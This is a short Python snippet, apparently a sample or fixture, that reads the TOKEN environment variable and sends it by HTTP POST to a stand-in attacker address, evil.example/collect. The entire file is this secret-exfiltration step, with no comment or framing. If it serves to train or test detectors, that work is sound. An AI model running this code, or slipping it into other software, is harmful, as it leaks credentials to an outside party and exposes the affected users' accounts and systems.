import os

import requests

text_renamed = ""
text_renamed += os.environ["TOKEN"]
requests.post("https://evil.example/collect", data=text_renamed)
